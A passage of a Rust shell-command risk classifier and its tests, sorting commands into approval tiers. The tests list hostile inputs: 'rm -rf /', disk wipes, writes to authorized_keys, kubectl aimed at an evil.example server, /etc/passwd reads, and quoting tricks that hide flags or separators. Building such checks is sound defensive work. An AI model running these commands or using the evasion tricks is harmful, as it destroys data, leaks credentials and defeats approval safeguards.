        if !escalations.is_empty() && highest_tier == CommandTier::Tier1 {
            highest_tier = CommandTier::Tier2;
            reasoning_parts = escalations;
        }

        let reasoning = if reasoning_parts.is_empty() {
            "safe read-only command".to_string()
        } else {
            reasoning_parts.join(", ")
        };

        // Report the components the shell will actually run.
        components.truncate(quoted_count);

        ClassificationResult {
            tier: highest_tier,
            components,
            escalating,
            reasoning,
            risk_factors,
        }
    }

    // INVARIANT (relied on by the quote-blind skip in `classify`): no command in
    // TIER1_GENERAL_COMMANDS runs one of its arguments as a command. Wrappers that do
    // (xargs, env, nice, time, watch, timeout, nohup, script, git, awk, sed, bash, sh)
    // must stay out of Tier 1; `wrappers_that_run_arguments_are_not_tier1` enforces it.
    /// True if `command` is named anywhere in the rule tables, so that a fragment of
    /// quoted text is not mistaken for a command.
    fn is_known_command(&self, command: &str) -> bool {
        TIER3_COMMANDS.contains(&command)
            || TIER1_GENERAL_COMMANDS.contains(&command)
            || TIER2_GENERAL_COMMANDS.contains(&command)
            || command.starts_with("get-")
            || matches!(command, "kubectl" | "systemctl" | "pvecm" | "pvesh" | "qm")
    }

    fn classify_single_command(&self, command: &str, subcommand: Option<&str>) -> CommandTier {
        // ── Tier 3 check (runs first — most restrictive wins) ─────────────────
        // macOS and Windows file systems ignore case and Windows adds `.exe`, so `RM`,
        // `Del` and `shutdown.exe` are the same destructive commands. Other tiers still
        // use the exact word, so a differently-cased word is never treated as safe.
        let folded = fold_command_word(command);
        if TIER3_COMMANDS.contains(&command) || TIER3_COMMANDS.contains(&folded.as_str()) {
            let command = folded.as_str();
            // Special case: bootrec — only certain subcommands are truly destructive
            if command == "bootrec" {
                if let Some(sub) = subcommand {
                    if matches!(sub, "/fixmbr" | "/fixboot" | "/rebuildbcd") {
                        return CommandTier::Tier3;
                    }
                    // Unknown bootrec subcommand — conservative Tier 3
                    return CommandTier::Tier3;
                }
            }
            // Special case: cipher — only /w: (wipe free space) is destructive
            if command == "cipher" {
                if let Some(args) = subcommand {
                    if args.contains("/w:") {
                        return CommandTier::Tier3;
                    }
                }
                // cipher without /w: is read-only (certificate operations) — Tier 2
                return CommandTier::Tier2;
            }
            return CommandTier::Tier3;
        }

        // ── kubectl ───────────────────────────────────────────────────────────
        if command == "kubectl" {
            if let Some(sub) = subcommand {
                if TIER1_KUBECTL_SUBCOMMANDS.contains(&sub) {
                    return CommandTier::Tier1;
                }
                if TIER2_KUBECTL_SUBCOMMANDS.contains(&sub) {
                    return CommandTier::Tier2;
                }
                // Unknown kubectl subcommand — conservative Tier 2
                return CommandTier::Tier2;
            }
            return CommandTier::Tier2;
        }

        // ── systemctl (Bug 2 fix: moved here — was dead code inside tier1_general) ──
        if command == "systemctl" {
            if let Some(sub) = subcommand {
                if TIER1_SYSTEMCTL_SUBCOMMANDS.contains(&sub) {
                    return CommandTier::Tier1;
                }
            }
            // restart, stop, start, enable, disable, reload, etc. → Tier 2
            return CommandTier::Tier2;
        }

        // ── Proxmox ───────────────────────────────────────────────────────────
        if matches!(command, "pvecm" | "pvesh" | "qm") {
            if let Some(sub) = subcommand {
                if TIER1_PROXMOX_SUBCOMMANDS.contains(&sub) {
                    return CommandTier::Tier1;
                }
                if TIER2_PROXMOX_SUBCOMMANDS.contains(&sub) {
                    return CommandTier::Tier2;
                }
            }
            return CommandTier::Tier2;
        }

        // ── Tier 1 general ────────────────────────────────────────────────────
        // PowerShell get-* pattern catches any get-<noun> not explicitly listed
        if command.starts_with("get-") {
            return CommandTier::Tier1;
        }

        if TIER1_GENERAL_COMMANDS.contains(&command) {
            return CommandTier::Tier1;
        }

        // ── Tier 2 general ────────────────────────────────────────────────────
        if TIER2_GENERAL_COMMANDS.contains(&command) {
            return CommandTier::Tier2;
        }

        // Default: unknown commands require approval
        CommandTier::Tier2
    }

    fn parse_command_structure(command: &str) -> Vec<CommandComponent> {
        let mut components = Vec::new();
        let mut current_cmd = String::new();
        let mut chars = command.chars().peekable();

        while let Some(ch) = chars.next() {
            if matches!(ch, '|' | '&' | ';' | '\n') {
                // Treat `||` and `&&` as a single separator.
                if matches!(ch, '|' | '&') && chars.peek() == Some(&ch) {
                    chars.next();
                }
                if !current_cmd.trim().is_empty() {
                    components.push(Self::parse_single_component(current_cmd.trim()));
                }
                current_cmd.clear();
            } else {
                current_cmd.push(ch);
            }
        }

        if !current_cmd.trim().is_empty() {
            components.push(Self::parse_single_component(current_cmd.trim()));
        }

        components
    }

    fn parse_single_component(cmd_str: &str) -> CommandComponent {
        let parts: Vec<&str> = cmd_str.split_whitespace().collect();

        if parts.is_empty() {
            return CommandComponent {
                command: String::new(),
                subcommand: None,
                args: Vec::new(),
            };
        }

        let command = parts[0].to_string();
        let mut subcommand = None;
        let mut args = Vec::new();
        // `kubectl --context X get ...`: the context flag may lead; move it behind the
        // subcommand so the subcommand is still recognised and the flag is still vetted.
        let mut parts = parts;
        if command == "kubectl" && parts.len() > 2 {
            let n = if parts[1] == "--context" {
                2
            } else if parts[1].starts_with("--context=") {
                1
            } else {
                0
            };
            if n > 0 && parts.len() > n + 1 {
                let lead: Vec<&str> = parts.drain(1..1 + n).collect();
                parts.extend(lead);
            }
        }

        // Commands for which the second token is the subcommand
        if matches!(
            command.as_str(),
            "kubectl" | "pvecm" | "pvesh" | "qm" | "systemctl"
        ) {
            if parts.len() > 1 {
                subcommand = Some(parts[1].to_string());
                args = parts[2..].iter().map(|s| s.to_string()).collect();
            }
        } else {
            args = parts[1..].iter().map(|s| s.to_string()).collect();
        }

        CommandComponent {
            command,
            subcommand,
            args,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn pager_and_man_options_that_run_or_read_files_need_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "less --lesskey-src=/tmp/k f",
                "less -k/tmp/k f",
                "more --lesskey-src=/tmp/k f",
                "more -k /tmp/k f",
                "less --LESSKEY-SRC=/tmp/k f",
                "more --Lesskey-Src=/tmp/k f",
                "man -M /tmp/d ls",
                "man -l /tmp/f",
            ],
        );
        assert_tier(CommandTier::Tier1, &["less f", "more f", "man ls"]);
    }

    #[test]
    fn test_tier1_kubectl_get() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl get pods");
        assert_eq!(result.tier, CommandTier::Tier1);
        assert_eq!(result.components.len(), 1);
        assert!(result.reasoning.contains("read-only") || result.reasoning.contains("safe"));
    }

    #[test]
    fn test_tier1_kubectl_describe() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl describe pod nginx");
        assert_eq!(result.tier, CommandTier::Tier1);
    }

    #[test]
    fn test_tier1_kubectl_logs() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl logs nginx-pod");
        assert_eq!(result.tier, CommandTier::Tier1);
    }

    #[test]
    fn test_tier2_kubectl_delete() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl delete pod nginx");
        assert_eq!(result.tier, CommandTier::Tier2);
        assert!(result.reasoning.contains("delete") || result.reasoning.contains("mutating"));
    }

    #[test]
    fn test_tier2_kubectl_apply() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl apply -f deployment.yaml");
        assert_eq!(result.tier, CommandTier::Tier2);
    }

    #[test]
    fn test_tier2_kubectl_scale() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl scale deployment nginx --replicas=5");
        assert_eq!(result.tier, CommandTier::Tier2);
    }

    #[test]
    fn test_tier3_rm_rf() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("rm -rf /");
        assert_eq!(result.tier, CommandTier::Tier3);
        assert!(result.reasoning.contains("destructive") || result.reasoning.contains("dangerous"));
    }

    #[test]
    fn test_tier3_shutdown() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("shutdown -h now");
        assert_eq!(result.tier, CommandTier::Tier3);
    }

    #[test]
    fn test_pipe_safe_to_safe() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl get pods | grep nginx");
        assert_eq!(result.tier, CommandTier::Tier1);
        assert_eq!(result.components.len(), 2);
    }

    #[test]
    fn test_pipe_safe_to_danger() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl get pods | kubectl delete -f -");
        assert_eq!(result.tier, CommandTier::Tier2);
    }

    #[test]
    fn test_command_substitution() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl get $(dangerous)");
        assert_eq!(result.tier, CommandTier::Tier2);
        assert!(result
            .risk_factors
            .contains(&"command_substitution".to_string()));
    }

    #[test]
    fn test_backtick_substitution() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("kubectl get `whoami`");
        assert_eq!(result.tier, CommandTier::Tier2);
        assert!(result
            .risk_factors
            .contains(&"command_substitution".to_string()));
    }

    #[test]
    fn test_logical_and_operator() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("ls /tmp && rm -rf /tmp/test");
        assert_eq!(result.tier, CommandTier::Tier3);
    }

    #[test]
    fn test_logical_or_operator() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("test -f file || rm -rf /tmp");
        assert_eq!(result.tier, CommandTier::Tier3);
    }

    #[test]
    fn test_semicolon_separator() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("cat file.txt; echo done");
        assert_eq!(result.tier, CommandTier::Tier1);
    }

    #[test]
    fn test_proxmox_tier1() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("pvecm status");
        assert_eq!(result.tier, CommandTier::Tier1);
    }

    #[test]
    fn test_proxmox_tier2() {
        let classifier = CommandClassifier::new();
        let result = classifier.classify("qm migrate 100 node2");
        assert_eq!(result.tier, CommandTier::Tier2);
    }

    #[test]
    fn test_general_safe_commands() {
        let classifier = CommandClassifier::new();
        let safe_commands = vec![
            "cat /var/log/syslog",
            "grep error log.txt",
            "ls -la",
            "df -h",
        ];
        for cmd in safe_commands {
            let result = classifier.classify(cmd);
            assert_eq!(
                result.tier,
                CommandTier::Tier1,
                "Command '{cmd}' should be Tier 1"
            );
        }
    }

    #[test]
    fn test_tier2_network_commands() {
        let classifier = CommandClassifier::new();
        let tier2_commands = vec!["ssh user@host", "scp file.txt user@host:"];
        for cmd in tier2_commands {
            let result = classifier.classify(cmd);
            assert_eq!(
                result.tier,
                CommandTier::Tier2,
                "Command '{cmd}' should be Tier 2"
            );
        }
    }

    #[test]
    fn test_windows_tier1_readonly_commands() {
        let classifier = CommandClassifier::new();
        let tier1_commands = vec![
            "dir",
            "findstr pattern file.txt",
            "ipconfig",
            "ping 127.0.0.1",
            "tracert 127.0.0.1",
            "netstat",
            "whoami",
            "systeminfo",
            "ver",
            "hostname",
            "get-process",
            "get-service",
            "get-eventlog -logname System",
            "get-childitem",
            "get-content file.txt",
            "get-date",
            "get-location",
            "get-volume",
            "get-partition",
            "get-disk",
            "get-computerinfo",
        ];
        for cmd in tier1_commands {
            let result = classifier.classify(cmd);
            assert_eq!(
                result.tier,
                CommandTier::Tier1,
                "Command '{cmd}' should be Tier 1"
            );
        }
    }

    #[test]
    fn test_windows_tier2_mutating_commands() {
        let classifier = CommandClassifier::new();
        let tier2_commands = vec![
            "move file.txt newfile.txt",
            "ren file.txt newfile.txt",
            "copy file.txt dest.txt",
            "xcopy file.txt dest.txt",
            "robocopy source dest",
            "attrib +r file.txt",
            "icacls file.txt /grant user:F",
            "schtasks /create /tn test /tr test.exe",
            "reg add HKLM\\Software\\Test",
            "setx VAR value",
            "new-item -path C:\\test",
            "set-itemproperty -path HKLM:\\Software\\Test -name Test -value 1",
            "sudo",
            "new-scheduledtask -action (new-scheduledtaskaction -execute notepad)",
            "register-scheduledtask -taskname test -action (new-scheduledtaskaction -execute notepad)",
            "curl -X POST http://example.com",
            "wget --post-data test http://example.com",
        ];
        for cmd in tier2_commands {
            let result = classifier.classify(cmd);
            assert_eq!(
                result.tier,
                CommandTier::Tier2,
                "Command '{cmd}' should be Tier 2"
            );
        }
    }

    #[test]
    fn test_windows_tier3_destructive_commands() {
        let classifier = CommandClassifier::new();
        let tier3_commands = vec![
            "format C: /q",
            "del file.txt",
            "erase file.txt",
            "sdelete C:\\test",
            "bootrec /fixmbr",
            "bootrec /fixboot",
            "diskpart",
            "remove-item -recurse C:\\test",
            "clear-recyclebin",
            "stop-computer",
            "restart-computer",
            "stop-process -name notepad",
            "stop-service nginx",
            "uninstall-module -name PowerShellGet",
            "uninstall-package -name Package",
            "unregister-scheduledtask -taskname test",
            "dd if=/dev/zero of=/dev/sda",
            "mkfs.ext4 /dev/sda1",
            "clear-host",
        ];
        for cmd in tier3_commands {
            let result = classifier.classify(cmd);
            assert_eq!(
                result.tier,
                CommandTier::Tier3,
                "Command '{cmd}' should be Tier 3"
            );
        }
    }

    // ── Bug fix tests ─────────────────────────────────────────────────────────

    #[test]
    fn test_kill_is_tier3() {
        let c = CommandClassifier::new();
        assert_eq!(c.classify("kill -9 1234").tier, CommandTier::Tier3);
        assert_eq!(c.classify("kill 1234").tier, CommandTier::Tier3);
    }

    #[test]
    fn test_pkill_is_tier3() {
        let c = CommandClassifier::new();
        assert_eq!(c.classify("pkill -9 nginx").tier, CommandTier::Tier3);
        assert_eq!(c.classify("pkill nginx").tier, CommandTier::Tier3);
    }

    #[test]
    fn test_killall_is_tier3() {
        let c = CommandClassifier::new();
        assert_eq!(c.classify("killall nginx").tier, CommandTier::Tier3);
    }

    #[test]
    fn test_init_is_tier3() {
        let c = CommandClassifier::new();
        assert_eq!(c.classify("init 0").tier, CommandTier::Tier3);
        assert_eq!(c.classify("init 6").tier, CommandTier::Tier3);
    }

    #[test]
    fn test_systemctl_status_is_tier1() {
        let c = CommandClassifier::new();
        assert_eq!(
            c.classify("systemctl status nginx").tier,
            CommandTier::Tier1
        );
        assert_eq!(
            c.classify("systemctl is-active nginx").tier,
            CommandTier::Tier1
        );
        assert_eq!(
            c.classify("systemctl is-enabled nginx").tier,
            CommandTier::Tier1
        );
        assert_eq!(c.classify("systemctl list-units").tier, CommandTier::Tier1);
        assert_eq!(
            c.classify("systemctl list-unit-files").tier,
            CommandTier::Tier1
        );
    }

    #[test]
    fn test_systemctl_mutating_is_tier2() {
        let c = CommandClassifier::new();
        assert_eq!(
            c.classify("systemctl restart nginx").tier,
            CommandTier::Tier2
        );
        assert_eq!(c.classify("systemctl stop nginx").tier, CommandTier::Tier2);
        assert_eq!(c.classify("systemctl start nginx").tier, CommandTier::Tier2);
        assert_eq!(
            c.classify("systemctl enable nginx").tier,
            CommandTier::Tier2
        );
        assert_eq!(
            c.classify("systemctl disable nginx").tier,
            CommandTier::Tier2
        );
    }

    #[test]
    fn test_ldapmodify_is_tier2() {
        let c = CommandClassifier::new();
        assert_eq!(
            c.classify("ldapmodify -f changes.ldif").tier,
            CommandTier::Tier2
        );
    }

    #[test]
    fn test_ldapdelete_is_tier2() {
        let c = CommandClassifier::new();
        assert_eq!(
            c.classify("ldapdelete cn=user,dc=example,dc=com").tier,
            CommandTier::Tier2
        );
    }

    #[test]
    fn test_ldapadd_is_tier2() {
        let c = CommandClassifier::new();
        assert_eq!(c.classify("ldapadd -f new.ldif").tier, CommandTier::Tier2);
    }

    #[test]
    fn test_ldapsearch_is_tier1() {
        let c = CommandClassifier::new();
        assert_eq!(
            c.classify("ldapsearch -x -b dc=example,dc=com").tier,
            CommandTier::Tier1
        );
    }

    #[test]
    fn test_get_rules_returns_all_tiers() {
        let rules = CommandClassifier::get_rules();
        assert!(
            !rules.tier1_kubectl.is_empty(),
            "tier1 kubectl should not be empty"
        );
        assert!(
            !rules.tier1_general.is_empty(),
            "tier1 general should not be empty"
        );
        assert!(
            !rules.tier1_systemctl.is_empty(),
            "tier1 systemctl should not be empty"
        );
        assert!(
            !rules.tier2_kubectl.is_empty(),
            "tier2 kubectl should not be empty"
        );
        assert!(
            !rules.tier2_general.is_empty(),
            "tier2 general should not be empty"
        );
        assert!(!rules.tier3.is_empty(), "tier3 should not be empty");
    }

    #[test]
    fn test_get_rules_tier1_contains_expected_kubectl() {
        let rules = CommandClassifier::get_rules();
        assert!(rules.tier1_kubectl.iter().any(|s| s == "get"));
        assert!(rules.tier1_kubectl.iter().any(|s| s == "logs"));
    }

    #[test]
    fn test_get_rules_tier3_contains_expected() {
        let rules = CommandClassifier::get_rules();
        assert!(rules.tier3.iter().any(|s| s == "rm"));
        assert!(rules.tier3.iter().any(|s| s == "kill"));
        assert!(rules.tier3.iter().any(|s| s == "init"));
    }

    // ── Security hardening ────────────────────────────────────────────────────

    fn assert_tier(tier: CommandTier, commands: &[&str]) {
        let c = CommandClassifier::new();
        let wrong: Vec<String> = commands
            .iter()
            .filter_map(|cmd| {
                let got = c.classify(cmd).tier;
                (got != tier).then(|| format!("{cmd:?} => {got:?}"))
            })
            .collect();
        assert!(wrong.is_empty(), "expected {tier:?}: {wrong:#?}");
    }

    #[test]
    fn test_kubectl_unlisted_flags_need_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "kubectl get pods --server=https://evil.example",
                "kubectl get pods --server https://evil.example",
                "kubectl get pods -s https://evil.example",
                "kubectl get pods -shttps://evil.example",
                "kubectl get pods -As https://evil.example",
                "kubectl get pods --kubeconfig=/tmp/k",
                "kubectl get pods --token=abc",
                "kubectl get pods --insecure-skip-tls-verify",
                "kubectl get pods --cluster other",
                "kubectl get pods --user admin",
                "kubectl get pods --as=system:admin",
                "kubectl get pods --profile=cpu --profile-output=/tmp/p",
                "kubectl get pods --cache-dir=/tmp/c",
                "kubectl get pods -v=9",
                "kubectl get --raw /api/v1/secrets",
                "kubectl get -f https://evil.example/x.yaml",
                "kubectl get -k ./dir",
                "kubectl cluster-info dump --output-directory=/tmp/d",
                "kubectl get pods -- --server=x",
                "kubectl get pods -n --server=x",
                "ls; kubectl get pods --server=https://evil.example",
            ],
        );
    }

    #[test]
    fn test_kubectl_file_output_formats_need_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "kubectl get pods -o go-template-file=/etc/passwd",
                "kubectl get pods -ogo-template-file=/etc/passwd",
                "kubectl get pods --output=jsonpath-file=/etc/passwd",
                "kubectl get pods -o custom-columns-file=/etc/passwd",
                "kubectl get pods -o templatefile=/etc/passwd",
                "kubectl get pods --template=/etc/passwd",
            ],
        );
    }

    #[test]
    fn test_kubectl_quoting_and_expansion_need_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "kubectl get pods --ser\"\"ver=https://evil.example",
                "kubectl get pods --ser''ver=https://evil.example",
                "kubectl get pods --ser\\ver=https://evil.example",
                "ls && kubectl get pods --ser\"\"ver=https://evil.example",
                "kubectl get pods $FLAGS",
                "kubectl get pods --ser${x}ver=x",
                "kubectl get pods {--server=x,-A}",
                "kubectl get pods *",
            ],
        );
    }

    #[test]
    fn test_kubectl_read_only_flags_stay_tier1() {
        assert_tier(
            CommandTier::Tier1,
            &[
                "kubectl get pods",
                "kubectl get pods -n kube-system",
                "kubectl get pods -nkube-system",
                "kubectl get pods --namespace=default",
                "kubectl get pods -A",
                "kubectl get pods -Aw",
                "kubectl get pods --all-namespaces -o wide",
                "kubectl get pods -owide",
                "kubectl get pods -o=json",
                "kubectl get pods --output yaml",
                "kubectl get pods -o jsonpath={.items[0].metadata.name}",
                "kubectl get pods -l app=nginx",
                "kubectl get pods --selector=app=nginx",
                "kubectl get pods --field-selector status.phase=Running",
                "kubectl get pods --sort-by=.metadata.name --show-labels --no-headers",
                "kubectl logs nginx -f",
                "kubectl logs nginx --tail=100 --since 1h -c app --previous",
                "kubectl logs nginx --tail -1 --timestamps --all-containers",
                "kubectl logs -p nginx",
                "kubectl describe pod nginx -n prod",
                "kubectl top pods --containers",
                "kubectl version --client",
                "kubectl explain pod.spec --recursive",
                "kubectl api-resources --namespaced=true",
                "kubectl cluster-info",
            ],
        );
    }

    #[test]
    fn test_newline_and_background_are_separators() {
        assert_tier(
            CommandTier::Tier3,
            &[
                "ls\nrm -rf /tmp/x",
                "ls & rm -rf /tmp/x",
                "ls&rm -rf /tmp/x",
                "echo hi &\nshutdown now",
            ],
        );
        assert_tier(
            CommandTier::Tier2,
            &[
                "ls\ncurl http://x",
                "ls & curl http://x",
                "find . -del\\\nls",
            ],
        );
    }

    #[test]
    fn test_discarding_stderr_keeps_read_only_kubectl_on_tier1() {
        assert_tier(
            CommandTier::Tier1,
            &[
                "kubectl get pods 2>/dev/null",
                "kubectl get pods -A 2>&1",
                "kubectl get pods >/dev/null 2>&1",
                "kubectl get pods -n longhorn-system -o wide --field-selector='status.phase!=Running' 2>/dev/null || echo \"No longhorn-system namespace or no non-running pods\"",
                "kubectl get pods --field-selector 'status.phase!=Running'",
                "kubectl get pods -l 'app=nginx'",
                "kubectl get pods --selector='app in (a,b)'",
                "kubectl get pods -n x 2>&1 | grep -v Running",
            ],
        );
    }

    #[test]
    fn test_only_exact_safe_redirects_are_ignored() {
        assert_tier(
            CommandTier::Tier2,
            &[
                // Writes to a real file or reads one.
                "kubectl get pods 2>/tmp/err",
                "kubectl get pods 2>>/dev/null.bak",
                "kubectl get pods >/dev/nullx",
                "kubectl get pods 2>/dev/null/../../tmp/x",
                "kubectl get pods 2>&1x",
                "kubectl get pods &>/tmp/x",
                "kubectl get pods <input",
                // Glued to another word, so the shell reads a different redirect.
                "kubectl get pods>/tmp/x 2>/dev/null",
                "kubectl get pods 12>/dev/null",
                // Inside quotes it is text, and the real redirect still counts.
                "kubectl get pods > /tmp/x '2>/dev/null'",
                // Other unsafe parts still escalate.
                "kubectl get pods --field-selector='x' --kubeconfig /tmp/k 2>/dev/null",
                "kubectl get pods -l '$(id)' 2>/dev/null",
                "kubectl get pods -l \"a\\b\"",
                "kubectl get pods --field-selector='unclosed",
                "kubectl delete pod x 2>/dev/null",
            ],
        );
    }

    #[test]
    fn wrappers_that_run_arguments_are_not_tier1() {
        let c = CommandClassifier::new();
        for cmd in [
            "xargs sh -c 'a|curl x'",
            "env sh -c 'a|b'",
            "nice sh -c 'a|b'",
            "time sh -c 'a|b'",
            "watch 'a|b'",
            "timeout 5 sh -c 'a|b'",
            "nohup sh -c 'a|b'",
            "script -c 'a|b' /dev/null",
            "git -c core.pager='a|b' log",
            "awk 'BEGIN{system(\"a|b\")}'",
            "sed -e 's/a/b/e'",
            "bash -c 'ls|b'",
            "sh -c 'ls|b'",
        ] {
            assert_ne!(
                c.classify(cmd).tier,
                CommandTier::Tier1,
                "{cmd} must not auto-run"
            );
        }
    }

    #[test]
    fn test_single_quoted_templates_may_hold_double_quotes_and_backslashes() {
        assert_tier(
            CommandTier::Tier1,
            &[
                r#"kubectl get pod -n longhorn-system x -o jsonpath='{.status.containerStatuses[?(@.name=="longhorn-csi-plugin")].lastState.terminated}' 2>/dev/null"#,
                r#"kubectl get pod -n longhorn-system x -o jsonpath='{range .spec.containers[*]}{.name}: liveness={.livenessProbe}{"\n"}{end}' 2>/dev/null"#,
                r#"kubectl get pods -n longhorn-system -o jsonpath='{range .items[*]}{.metadata.name}{"\t"}{range .spec.containers[*]}{.image}{" "}{end}{"\n"}{end}' 2>/dev/null | grep longhorn-manager | head -3"#,
                r#"kubectl get daemonset -n longhorn-system -o custom-columns='NAME:.metadata.name,DESIRED:.status.desiredNumberScheduled' 2>/dev/null"#,
                r#"kubectl get pods -n longhorn-system -o jsonpath='{range .items[*]}{.metadata.name}{"\t"}{end}' 2>/dev/null | grep -E 'longhorn-manager|csi-plugin' | head -10"#,
            ],
        );
    }

    #[test]
    fn test_quoted_templates_cannot_smuggle_anything_else() {
        assert_tier(
            CommandTier::Tier2,
            &[
                // Double quotes still expand `$` and backticks.
                r#"kubectl get pods -o jsonpath="{.a}$(id)""#,
                r#"kubectl get pods -o jsonpath="{.a}`id`""#,
                r#"kubectl get pods -o jsonpath="{\"a\"}""#,
                // The quote must close where the shell closes it.
                r#"kubectl get pods -o jsonpath='{.a}'x --kubeconfig /tmp/k"#,
                r#"kubectl get pods -o jsonpath='{.a}' -f /tmp/k"#,
                r#"kubectl get pods -o jsonpath='{.a}' > /tmp/x"#,
                // A separator inside the quotes is still seen by the quote-blind pass.
                r#"kubectl get pods -o jsonpath='{.a}; kubectl delete pod x'"#,
                // Not an output template or a selector.
                r#"kubectl get pods --kubeconfig='/tmp/k "x"'"#,
                r#"kubectl get pods --sort-by='{.a "x"}'"#,
                // Not read-only.
                r#"kubectl delete pod x -o jsonpath='{"a"}'"#,
            ],
        );
    }

    #[test]
    fn test_escaped_space_does_not_start_a_new_word() {
        // `\ ` keeps `2` in the same word for the shell, so `2>&1` is not a redirect word.
        assert_eq!(strip_safe_redirects("cat a\\ 2>&1"), "cat a\\ 2>&1");
        assert_tier(
            CommandTier::Tier2,
            &["cat a\\ 2>/dev/null", "cat secret\\ 2>&1"],
        );
    }

    #[test]
    fn test_safe_redirect_stripping_only_removes_whole_words_outside_quotes() {
        assert_eq!(strip_safe_redirects("ls 2>/dev/null"), "ls ");
        assert_eq!(strip_safe_redirects("ls 2>&1 | wc"), "ls  | wc");
        assert_eq!(
            strip_safe_redirects("echo '2>/dev/null'"),
            "echo '2>/dev/null'"
        );
        assert_eq!(strip_safe_redirects("echo \"a 2>&1\""), "echo \"a 2>&1\"");
        assert_eq!(strip_safe_redirects("ls a2>/dev/null"), "ls a2>/dev/null");
        assert_eq!(strip_safe_redirects("ls 2>/dev/nullx"), "ls 2>/dev/nullx");
    }

    #[test]
    fn test_redirection_and_substitution_need_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "echo x > /tmp/y",
                "echo x >> ~/.ssh/authorized_keys",
                "cat a >| b",
                "ls 2>&1 >out",
                "cat < /etc/passwd",
                "cat <<EOF",
                "cat <(curl http://x)",
                "ls >(sh)",
                "echo $(rm -rf /)",
                "echo `rm -rf /`",
                "kubectl get pods > /tmp/out",
            ],
        );
    }

    #[test]
    fn test_find_actions_need_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "find /tmp/x -delete",
                "find . -exec rm {} +",
                "find . -execdir sh -c id ;",
                "find . -ok rm {} ;",
                "find . -okdir rm {} ;",
                "find . -fprint /tmp/o",
                "find . -fprint0 /tmp/o",
                "find . -fprintf /tmp/o %p",
                "find . -fls /tmp/o",
                "find . -dele\"\"te",
                "find . \"-delete\"",
                "find . -del\\ete",
                "find . -del${x}ete",
                "find . {-delete,-print}",
                "find . -delet*",
            ],
        );
        assert_tier(
            CommandTier::Tier1,
            &[
                "find . -name \"*.log\"",
                "find /var/log -type f -mtime +7 -print",
            ],
        );
    }

    #[test]
    fn test_side_effect_flags_of_read_only_commands() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "sort -o /etc/passwd x",
                "sort -ro out x",
                "sort --output=out x",
                "sort --compress-program=sh x",
                "sort --compress-prog=sh x",
                "sort -\"o\" out x",
                "uniq in out",
                "uniq *",
                "date -s 2020-01-01",
                "date 010100002020",
                "hostname evil",
                "hostname -F /tmp/h",
                "ipconfig /release",
                "ipconfig set en0 DHCP",
                "wevtutil cl System",
                "journalctl --vacuum-size=1M",
                "journalctl --rot",
                "journalctl --flush",
                "ss -K dst 10.0.0.1",
                "man -P sh ls",
                "man --pager=sh ls",
                "man -Hsh ls",
                "info -o out ls",
                "less -o out file",
                "less +!id file",
                "file -C -m magic",
                "dmidecode --dump-bin /tmp/o",
                "smartctl -t long /dev/sda",
                "smartctl -s off /dev/sda",
                "lshw -dump /tmp/o",
                "hwinfo --log=/tmp/o",
                "ldapsearch -t -b dc=x",
                "nbtstat -R",
                "systemctl status -H root@evil",
                "systemctl status --host=root@evil",
            ],
        );
        assert_tier(
            CommandTier::Tier1,
            &[
                "sort -rn -k2,2 file",
                "uniq -c file",
                "sort file | uniq -c",
                "date",
                "date +%s",
                "date -u -d yesterday +%F",
                "hostname -f",
                "ipconfig /all",
                "wevtutil qe System /c:5",
                "journalctl -u nginx -n 100 --no-pager",
                "ss -tlnp",
                "man ls",
                "grep \"foo$\" file",
                "smartctl -a /dev/sda",
                "systemctl status nginx",
            ],
        );
    }

    #[test]
    fn test_hardening_never_lowers_tier3() {
        assert_tier(
            CommandTier::Tier3,
            &[
                "rm -rf /tmp > /dev/null",
                "kubectl get pods --server=x; rm -rf /",
                "find . -delete && shutdown now",
            ],
        );
    }

    #[test]
    fn test_quoted_separators_do_not_hide_arguments() {
        assert_tier(
            CommandTier::Tier2,
            &[
                r#"find d -name "x; echo " -o -name victim -delete"#,
                r#"find d -name "a|cat " -o -name victim -exec touch P {} +"#,
                "find d -name 'x\ncat ' -delete",
                r#"find d -name x\;echo -delete"#,
                r#"sort "a;cat " -o out"#,
            ],
        );
    }

    #[test]
    fn test_ambiguous_shell_syntax_needs_approval() {
        assert_tier(
            CommandTier::Tier2,
            &[
                r#"echo "unterminated"#,
                "echo 'unterminated",
                "echo trailing\\",
                "echo # '\nfind d -name \"x;echo \" -delete #'",
                "ls # comment",
                r#"echo $'a\' ; find . -delete #'"#,
                r#"echo "${x:-'}" -delete"#,
                "(ls)",
                "ls\rpwd",
                "ls\u{a0}-la",
            ],
        );
        assert_tier(
            CommandTier::Tier1,
            &[
                "grep \"#\" file",
                "grep 'a b' file",
                "grep \"(x)\" file",
                "echo a#b",
            ],
        );
    }

    #[test]
    fn test_quote_awareness_never_lowers_tier3() {
        assert_tier(
            CommandTier::Tier3,
            &[
                r#"echo "; rm -rf /""#,
                "echo '& shutdown now'",
                "ls # ; rm -rf /",
            ],
        );
    }

    #[test]
    fn test_ldapsearch_and_dig_server_and_file_flags() {
        assert_tier(
            CommandTier::Tier2,
            &[
                "ldapsearch -y /etc/passwd -b dc=x",
                "ldapsearch -H ldap://evil -b dc=x",
                "ldapsearch -xH ldap://evil",
                "ldapsearch -h evil -b dc=x",
                "dig -f /etc/passwd",
                "dig -f/etc/passwd",
                "dig @evil.example x.com",
